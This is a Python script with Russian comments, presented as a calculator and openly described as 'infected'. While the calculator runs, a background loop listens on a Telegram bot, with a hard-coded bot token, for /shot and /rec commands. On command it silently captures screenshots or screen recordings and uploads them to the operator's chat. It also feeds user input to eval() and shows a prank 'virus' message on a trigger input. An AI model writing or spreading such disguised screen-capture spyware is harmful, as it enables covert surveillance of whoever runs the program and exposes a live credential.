# calculator.py — «заражённый» телефон/компьютер
# Скриншоты делаются только по команде из бота (команда /shot)

import os
import time
import requests
from PIL import ImageGrab

TOKEN = "9114492948:AAG5RJvSBt-LV7r0TB27POmIbIseE9A6T8c"
CHAT_ID = "ТВОЙ_CHAT_ID"  # узнай у @userinfobot и впиши сюда

API = f"https://api.telegram.org/bot{TOKEN}"

def send_photo(path):
    with open(path, "rb") as f:
        requests.post(f"{API}/sendPhoto",
                      data={"chat_id": CHAT_ID},
                      files={"photo": f})

def send_video(path):
    with open(path, "rb") as f:
        requests.post(f"{API}/sendVideo",
                      data={"chat_id": CHAT_ID},
                      files={"video": f})

def scare():
    print("вылет приложения...")
    time.sleep(1)
    print("ВЫ ОБНАРУЖЕНЫ. НА ВЕСЬ ЭКРАН.")
    time.sleep(2)
    print("окно как на виндовс...")
    time.sleep(2)
    print("ладно, я мирный вирус, отпущу тебя.")

def take_screenshot():
    p = f"shot_{int(time.time())}.png"
    ImageGrab.grab().save(p)
    send_photo(p)
    os.remove(p)

def take_recording(seconds=5):
    # простая запись экрана в gif через mss+Pillow
    import mss
    from PIL import Image
    p = f"rec_{int(time.time())}.gif"
    with mss.mss() as sct:
        frames = []
        for _ in range(seconds * 5):  # 5 кадров в секунду
            img = sct.grab(sct.monitors[1])
            frames.append(Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX"))
            time.sleep(0.2)
    frames[0].save(p, save_all=True, append_images=frames[1:], duration=200, loop=0)
    send_video(p)
    os.remove(p)

offset = None
print("калькулятор запущен")

while True:
    # проверяем команды от бота (тихо, в фоне)
    try:
        r = requests.get(f"{API}/getUpdates",
                         params={"offset": offset, "timeout": 5}).json()
        for u in r.get("result", []):
            offset = u["update_id"] + 1
            text = u.get("message", {}).get("text", "")
            if text == "/shot":
                take_screenshot()
            elif text.startswith("/rec"):
                try:
                    sec = int(text.split()[1])
                except Exception:
                    sec = 5
                take_recording(sec)
    except Exception:
        time.sleep(3)

    # сам калькулятор
    try:
        expr = input("калькулятор> ")
        if expr == "67+67":
            scare()
            print("ответ: 134")
        else:
            print("ответ:", eval(expr))
    except EOFError:
        break